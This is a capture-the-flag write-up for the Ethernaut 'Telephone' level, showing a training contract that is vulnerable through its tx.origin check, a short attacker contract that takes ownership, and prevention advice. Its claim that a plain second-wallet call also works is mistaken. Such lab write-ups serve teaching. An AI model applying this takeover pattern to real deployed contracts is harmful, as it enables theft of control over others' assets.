# [Challenge 4: Telephone](https://ethernaut.openzeppelin.com/level/0x2C2307bb8824a0AbBf2CC7D76d8e63374D2f8446)

The goal of this challenge is to become the owner.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Telephone {
    address public owner;

    constructor() {
        owner = msg.sender;
    }

    function changeOwner(address _owner) public {
        if (tx.origin != msg.sender) {
            owner = _owner;
        }
    }
}
```

## 1. Understanding.
The contract intends to protect owner changing by requiring `tx.origin` and `msg.sender` to be different. The purpose here probably is that the caller might change the owner with their own address and therefore it would be right to check if those are different.

## 2. Hypothesizing.
However, it's obvious that one can just use a different address to change the owner with their own via a contract or simply via another wallet call.

**The attack is simple: call `changeOwner()` with my wallet address as an argument.**

## 3. Attack.
**Step 0: Arrange**

Since I need to interact with another contract, I have to establish its interface:
```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

interface ITarget {
    function changeOwner(address _owner) external;
}
```

And declare it in the contract:
```solidity
ITarget target;

constructor(address targetAddress) {
    target = ITarget(targetAddress);
}
```

**Step 1: Call `changeOwner()**
```solidity
function attack() external {
    target.changeOwner(0xE1Fe1eae77b6B27E5cC573d5C550BbFeE2b2f882);
}
```

After the transaction passed, 
### **Challenge solved.**

P.S. My contract is deployed at [`0x27c429F16AB7CC80FB933d0AeBF9A5bD7F1AA73e`](https://sepolia.etherscan.io/address/0x27c429F16AB7CC80FB933d0AeBF9A5bD7F1AA73e).

## 4. Prevent.
The main problems here are:

1. Very vulnerable ownership change: One shouldn't use publicly accessible functions for crucial state-changing behaviour. Instead, one can rely on heavily audited and widely used `onlyOwner` modifier, that protects anyone but the owner to call certain functions.

2. Confusion between `tx.origin` and `msg.sender`: `tx.origin` is the original caller of the transaction chain. For this chain:

    **EOA -> Side Contract -> Telephone**

    `tx.origin` is the **EOA**. As for `msg.sender`, it is the caller of a specific function. Here it's the **Side Contract** that calls **Telephone**.

    So, the key lesson here is to disinguish those two different instances, use them carefully and better do not use them together, especially in important functions and contract behaviours.